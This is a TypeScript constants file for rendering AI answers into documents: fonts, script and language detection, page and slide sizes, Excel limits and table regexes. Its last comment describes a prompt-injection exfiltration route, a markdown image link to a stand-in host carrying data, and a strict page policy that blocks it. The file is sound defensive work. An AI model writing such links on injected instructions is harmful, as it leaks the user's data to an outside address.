import { BlockKind } from '../enums/document-node.enum';

/**
 * How answers are rendered into documents (F3, ADR-107).
 */

/** Links keep their target only for these schemes; anything else stays plain text. */
export const ALLOWED_LINK_PROTOCOLS: readonly string[] = ['http:', 'https:', 'mailto:'];

/** A fenced code block's language, as passed to a highlighter. */
export const CODE_LANGUAGE_PATTERN = /^[A-Za-z0-9+#.-]{1,24}$/u;

/** Letters of right-to-left scripts: Hebrew, Arabic, Syriac, Thaana and their forms. */
export const RTL_LETTER = /[\u0590-\u08FF\uFB1D-\uFDFF\uFE70-\uFEFF]/u;

/** Any other letter. The majority of letters decides a paragraph's direction. */
export const LTR_LETTER = /\p{L}/u;

export const MAX_HEADING_LEVEL = 6;

/** Links and addresses are Latin whatever the language, so they do not vote on direction. */
export const URL_TEXT = /(?:https?:\/\/|www\.)\S+/giu;

/** Letters only Urdu uses among the Arabic-script languages. */
export const URDU_LETTER = /[\u0679\u0688\u0691\u06BA\u06BE\u06C1\u06D2]/u;
/** Letters Persian adds to Arabic, and its own forms of kaf and yeh. */
export const PERSIAN_LETTER = /[\u067E\u0686\u0698\u06A9\u06AF\u06CC]/u;
export const HEBREW_LETTER = /[\u0590-\u05FF]/u;

/** `<br>` in its usual spellings; a writer has no other way to break a line in a table cell. */
export const HTML_LINE_BREAK = /<br\s{0,2}\/?>/iu;

/** Lines up to this long, one under the other, were written as lines: nobody wraps a text there. */
// invariant(math): shorter than the 65 to 80 characters text is wrapped at
export const LINE_BLOCK_MAX_CHARS = 60;

/** A character of a script written without spaces, or its punctuation. */
export const UNSPACED_SCRIPT_CHAR =
  /[\p{Script=Han}\p{Script=Hiragana}\p{Script=Katakana}\p{Script=Thai}\u3000-\u303F\uFF00-\uFF60]/u;

/** Drawn on the letter before it, so it takes no room of its own. */
export const COMBINING_MARK = /[\p{Mn}\p{Me}\p{Cf}]/u;

/** Drawn two Latin letters wide: East Asian characters and emoji. */
export const WIDE_CHARACTER =
  /[\p{Script=Han}\p{Script=Hangul}\p{Script=Hiragana}\p{Script=Katakana}\p{Emoji_Presentation}\u3000-\u303F\uFF01-\uFF60\uFFE0-\uFFE6]/u;

/**
 * Languages told by their script alone, the first match first: kana before Han, or Japanese would
 * be read as Chinese. Latin and Cyrillic text could be many languages, so it is not named.
 */
export const SCRIPT_LANGUAGES: ReadonlyArray<readonly [string, RegExp]> = [
  ['ja', /[\p{Script=Hiragana}\p{Script=Katakana}]/gu],
  ['ko', /\p{Script=Hangul}/gu],
  ['zh', /\p{Script=Han}/gu],
  ['hi', /\p{Script=Devanagari}/gu],
  ['th', /\p{Script=Thai}/gu],
];

/** Kana are a part of every Japanese sentence, never most of it. */
// invariant(math): one sixth of the letters
export const SCRIPT_LANGUAGE_SHARE = 6;

/** Put before the body fonts for Urdu, which is written in Nastaliq. */
export const URDU_BODY_FONT = 'Noto Nastaliq Urdu';

/** Title used when the answer has no heading and the caller gave none. */
export const DEFAULT_DOCUMENT_TITLE = 'Document';

/**
 * Body fonts, in fallback order. The Noto families ship in the service image
 * (fonts-noto-core, fonts-noto-cjk) and cover all 13 app locales. The Windows
 * families let the same renderer run in local tests.
 */
export const DOCUMENT_BODY_FONTS: readonly string[] = [
  'Noto Sans',
  'Noto Sans Arabic',
  'Noto Sans Hebrew',
  'Noto Sans Devanagari',
  'Noto Sans Thai',
  'Noto Sans Math',
  // After the text fonts, for it also holds plain digits, and before the symbols, which draw a part
  // of a joined emoji on its own.
  'Noto Color Emoji',
  'Noto Sans Symbols',
  'Noto Sans Symbols2',
  'Noto Sans CJK SC',
  'Noto Sans CJK JP',
  'Segoe UI',
  'Arial',
  'Nirmala UI',
  'Leelawadee UI',
  'Microsoft YaHei',
  'Yu Gothic',
  'Segoe UI Emoji',
];

/**
 * Mathematical operators, the minus sign aside. Noto Sans has few of them and builds the others from
 * parts that miss each other ("≠" came out as "= /"), so all are drawn in a font made for them.
 */
export const MATH_OPERATOR = /[\u2200-\u2211\u2213-\u22FF]/u;
export const MATH_FONTS: readonly string[] = ['Noto Sans Math', 'Cambria Math'];

/** Height of a line in every font, or a line with an emoji or an Arabic word stands off its bullet. */
// invariant(math): the height of a Latin capital
export const PDF_LINE_TOP = '0.72em';

/** Put first after Latin for one language: the same Han character is drawn differently in each. */
export const LANGUAGE_BODY_FONTS: ReadonlyMap<string, string> = new Map([
  ['ja', 'Noto Sans CJK JP'],
  ['ko', 'Noto Sans CJK KR'],
  ['ur', URDU_BODY_FONT],
]);

/** A table this wide does not fit upright pages, so the document is laid out on landscape ones. */
// invariant(math): 9 columns of A4 portrait leave under 2 cm each
export const LANDSCAPE_TABLE_COLUMNS = 9;
/** Points of text per page width inside the margins, upright and landscape (A4, 2 cm). */
// invariant(unit): (210 - 40) mm and (297 - 40) mm in points
export const PDF_TEXT_WIDTH = { portrait: 481, landscape: 728 } as const;
export const PDF_BODY_POINTS = 11;
/** Smallest print a wide table is reduced to. */
// invariant(unit): 6 pt, the smallest print the eye reads on paper
export const PDF_MIN_TABLE_POINTS = 6;
/** Average width of a letter against its size. */
// invariant(math): bold Noto Sans, rounded up
export const PDF_LETTER_RATIO = 0.62;
/** Lets a word that is wider than its column break; invisible, and never put in a word that fits. */
export const WORD_BREAK = '\u200B';

export const DOCUMENT_MONO_FONTS: readonly string[] = [
  'DejaVu Sans Mono',
  'Noto Sans Mono',
  'Consolas',
];

/** Directories searched for fonts; missing ones are skipped. */
export const TYPST_FONT_DIRECTORIES: readonly string[] = ['/usr/share/fonts', 'C:/Windows/Fonts'];

/** Word's fonts. Word shapes and orders RTL text itself. */
export const DOCX_BODY_FONT = 'Calibri';
export const DOCX_MONO_FONT = 'Consolas';
export const DOCX_CODE_SHADING = 'F2F2F2';
export const DOCX_TABLE_HEADER_SHADING = 'E7E6E6';
/** Half-points: 22 = 11 pt. */
export const DOCX_BODY_SIZE = 22;
export const DOCX_NUMBERING_REFERENCE = 'claw-numbered';
/** Twentieths of a point, the unit of Word's spacing. */
export const DOCX_SPACING = { paragraph: 120, list: 60, headingBefore: 240, cell: 40 } as const;
/** Half-points of a wide table's text: 22 for a normal one. */
// invariant(unit): 7 pt, the smallest Calibri the eye reads on paper
export const DOCX_MIN_TABLE_SIZE = 14;
/** Twentieths of a point one list or quote level moves in. */
export const DOCX_INDENT = 720;
/** A4, as Word measures it. */
// invariant(unit): 210 by 297 mm in twentieths of a point
export const DOCX_PAGE = { width: 11_906, height: 16_838 } as const;

/** Word picks fonts and spelling by these: the Han shapes, and letters Calibri does not have. */
export const DOCX_LANGUAGES: ReadonlyMap<
  string,
  { tag: string; eastAsia?: string; complex?: string }
> = new Map([
  ['ar', { tag: 'ar-SA', complex: 'Arial' }],
  ['fa', { tag: 'fa-IR', complex: 'Arial' }],
  ['ur', { tag: 'ur-PK', complex: 'Urdu Typesetting' }],
  ['he', { tag: 'he-IL', complex: 'Arial' }],
  ['hi', { tag: 'hi-IN', complex: 'Nirmala UI' }],
  ['th', { tag: 'th-TH', complex: 'Leelawadee UI' }],
  ['ja', { tag: 'ja-JP', eastAsia: 'Yu Gothic' }],
  ['ko', { tag: 'ko-KR', eastAsia: 'Malgun Gothic' }],
  ['zh', { tag: 'zh-CN', eastAsia: 'Microsoft YaHei' }],
]);

/** Excel refuses these in sheet names, and names longer than 31 characters. */
export const XLSX_SHEET_NAME_FORBIDDEN = /[[\]:*?/\\]/gu;
/** Excel refuses a sheet name that starts or ends with an apostrophe; those go (trimChars). */
export const XLSX_SHEET_NAME_EDGE_CHARS = "'";
export const XLSX_MAX_SHEET_NAME = 31;
// invariant(provider-limit): the most characters one Excel cell holds.
export const XLSX_MAX_CELL_CHARS = 32_767;
/** Column width in characters, bounded so one long cell cannot hide the rest. */
export const XLSX_MIN_COLUMN_WIDTH = 8;
export const XLSX_MAX_COLUMN_WIDTH = 60;
/** Points of one line of a cell, and the tallest row Excel can show. */
// invariant(unit): one line of the 11 pt text of XLSX_STYLES
export const XLSX_LINE_HEIGHT = 15;
// invariant(provider-limit): Excel refuses a taller row
export const XLSX_MAX_ROW_HEIGHT = 409;
/** XML 1.0 forbids these control characters; they are dropped. */
export const XML_INVALID_CODE_POINTS: ReadonlySet<number> = new Set([
  ...Array.from({ length: 9 }, (_, index) => index),
  0x0b,
  0x0c,
  ...Array.from({ length: 18 }, (_, index) => 0x0e + index),
  0xfffe,
  0xffff,
]);

export const PPTX_TITLE_FONT = 'Calibri';
export const PPTX_MONO_FONT = 'Consolas';
/**
 * Room on a slide, in lines and in Latin letters per line, at the sizes the deck uses. Text over it
 * continues on the next slide.
 */
// invariant(math): a 12.3 by 5.6 inch box at 20 pt, 14 pt fixed width and 14 pt
export const PPTX_BODY = { lines: 16, letters: 84 } as const;
// invariant(math): the same box
export const PPTX_CODE = { lines: 23, letters: 104 } as const;
// invariant(math): the same box, in points
export const PPTX_TABLE = { height: 403, width: 885, size: 14, smallSize: 10 } as const;
/** From this many columns on, a slide's table is set in the small size. */
// invariant(math): 9 columns leave under 100 points each
export const PPTX_SMALL_TABLE_COLUMNS = 9;
// invariant(math): letters two lines of the title slide hold at 40 pt
export const PPTX_TITLE_SLIDE_LETTERS = 80;
// invariant(math): average width of a letter, and height of a line, against the text size
export const PPTX_LETTER_RATIO = 0.52;
export const PPTX_LINE_RATIO = 1.2;
// invariant(math): the margins above and under a table cell, in lines
export const PPTX_ROW_PADDING_LINES = 0.5;
/** Title sizes by the letters they have to hold on two lines. */
// invariant(math): a 12.3 inch box
export const PPTX_TITLE_SIZES: ReadonlyArray<readonly [number, number]> = [
  [110, 28],
  [160, 20],
  [240, 14],
];
export const PPTX_SMALLEST_TITLE = 11;

/**
 * A filename named in the line just before a code block ("`src/app.ts`",
 * "File: main.py").
 */
export const ZIP_FILENAME_HINT =
  /[\p{L}\p{N}_-][\p{L}\p{M}\p{N}_.\-\u200C]{0,80}\.[A-Za-z0-9]{1,8}/uy;
/** Directories before the file name, walked in code so no regex repeats a repeating group. */
export const ZIP_MAX_HINT_DIRECTORIES = 4;
export const ZIP_DIRECTORY_CHARACTER = /[\p{L}\p{M}\p{N}_.\-\u200C]/u;
export const ZIP_MAX_HINT_LENGTH = 120;
/** The blocks of an answer that each become one file of a ZIP. */
export const ZIP_FILE_BLOCKS: ReadonlySet<BlockKind> = new Set([BlockKind.CODE, BlockKind.TABLE]);

/** File extension for a fenced code block's language. */
export const CODE_LANGUAGE_EXTENSIONS: Readonly<Record<string, string>> = {
  bash: 'sh',
  c: 'c',
  cpp: 'cpp',
  cs: 'cs',
  csharp: 'cs',
  css: 'css',
  csv: 'csv',
  dart: 'dart',
  dockerfile: 'Dockerfile',
  go: 'go',
  golang: 'go',
  h: 'h',
  html: 'html',
  java: 'java',
  javascript: 'js',
  js: 'js',
  json: 'json',
  jsx: 'jsx',
  kotlin: 'kt',
  kt: 'kt',
  markdown: 'md',
  md: 'md',
  php: 'php',
  powershell: 'ps1',
  ps1: 'ps1',
  py: 'py',
  python: 'py',
  r: 'r',
  rb: 'rb',
  ruby: 'rb',
  rs: 'rs',
  rust: 'rs',
  scala: 'scala',
  sh: 'sh',
  shell: 'sh',
  sql: 'sql',
  swift: 'swift',
  ts: 'ts',
  tsx: 'tsx',
  typescript: 'ts',
  xml: 'xml',
  yaml: 'yaml',
  yml: 'yml',
  zsh: 'sh',
};

/** A line of a pipe table: starts and ends with `|`. */
export const PIPE_TABLE_LINE = /^\s*\|.*\|\s*$/u;

/**
 * One trimmed cell of a pipe table's separator row (`|---|:--:|`). The row is split on `|` in
 * code, not matched whole: the one-regex form was flagged by CodeQL js/polynomial-redos (its
 * optional `|` between two `\s*` made a long run of blanks cost the square of its length).
 */
export const PIPE_TABLE_SEPARATOR_CELL = /^:?-{3,}:?$/u;

/** A fenced code block's opening or closing line. */
export const CODE_FENCE_LINE = /^\s*(?:```|~~~)/u;

/**
 * The stateless internal PDF render (live-service session exports): a long video's summary, report
 * and captions. Fits the JSON body limit at the worst bytes per character.
 */
export const RENDER_PDF_MAX_CONTENT_CHARS = 600_000;

/**
 * What a created web page may load: its own style and pictures written into it, nothing else. A model
 * can be talked into writing `![](https://other.example/?d=...)` by a file the owner opened; the page
 * must not let the reader's browser carry that out.
 */
// invariant(security): a created page is standalone, so it never needs to reach another address
export const HTML_PAGE_POLICY =
  "default-src 'none'; style-src 'unsafe-inline'; img-src data:; base-uri 'none'; form-action 'none'";
